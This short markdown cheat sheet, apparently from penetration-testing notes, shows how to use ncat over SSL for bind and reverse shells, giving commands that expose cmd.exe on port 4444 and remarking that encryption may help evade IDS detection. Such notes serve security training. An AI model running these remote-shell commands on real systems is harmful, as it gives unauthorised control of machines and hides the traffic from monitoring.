## Goals
* Improved, authenticated and encrypted version of nc
* Preferred.

## Direct shell binding
To connect to A with SSL encryption enabled, preventing eavesdropping, and possibly even IDS detection
* A - Listen and bind: `ncat --exec cmd.exe --allow B-ip -vnl 4444 --ssl`
* B - Connect and control: `ncat -v A-ip 4444 --ssl`

## Reverse shell binding
* A - Listen: `ncat --allow B-ip -vnl 4444 --ssl`
* B - Connect and control: `ncat --exec cmd.exe -v A-ip 4444 --ssl`